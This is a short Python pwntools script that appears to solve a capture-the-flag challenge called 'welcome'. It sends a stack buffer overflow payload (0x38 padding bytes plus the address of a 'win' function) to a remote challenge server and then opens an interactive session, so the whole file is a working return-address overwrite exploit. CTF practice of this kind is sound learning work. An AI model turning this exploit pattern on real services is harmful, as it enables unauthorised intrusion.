from pwn import *

context(os='linux', arch='amd64')
e = ELF('./welcome')


#p = process('./welcome')
p = remote('pwn.h4ckingga.me', 10001)

win = e.sym['win']

payload = b'A'*0x38 + p64(win)

p.sendlineafter(b'pwnable?', payload)

p.interactive()
